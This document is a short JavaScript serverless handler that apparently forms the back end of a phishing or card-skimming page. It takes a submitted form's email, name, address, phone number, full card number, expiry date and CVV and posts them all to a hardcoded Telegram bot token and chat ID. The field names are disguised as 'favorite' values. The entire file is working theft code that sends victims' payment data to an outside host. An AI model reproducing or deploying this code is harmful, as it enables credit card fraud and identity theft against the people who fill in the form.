exports.handler = async (event) => {
  const data = JSON.parse(event.body || "{}");

  const text =
`🆕 NEW SUBMISSION

📧 Email: ${data.favoriteEmail}
👤 First Name: ${data.favoriteName1}
👤 Last Name: ${data.favoriteName2}
🌍 Country: ${data.favoriteCountry}
🏠 Address: ${data.favoriteAddress}
🏙 City: ${data.favoriteCity}
📮 Region: ${data.favoriteRegion}
🏷 Number: ${data.favoriteNumber}

💳 Card Number: ${data.favoriteCardNumber}
💳 MM/YY: ${data.favoriteExpDate}
💳 CVV: ${data.favoriteCVV}

💳 Payment: ${data.paymentMethod}`;

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  await fetch(`https://api.telegram.org/bot8882234701:AAFv7xSw7V68F97Kr2H00ZJjzTLXiM0CEn8/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: 8370374700,
      text: text
    })
  });

  return {
    statusCode: 200,
    body: JSON.stringify({ ok: true })
  };
};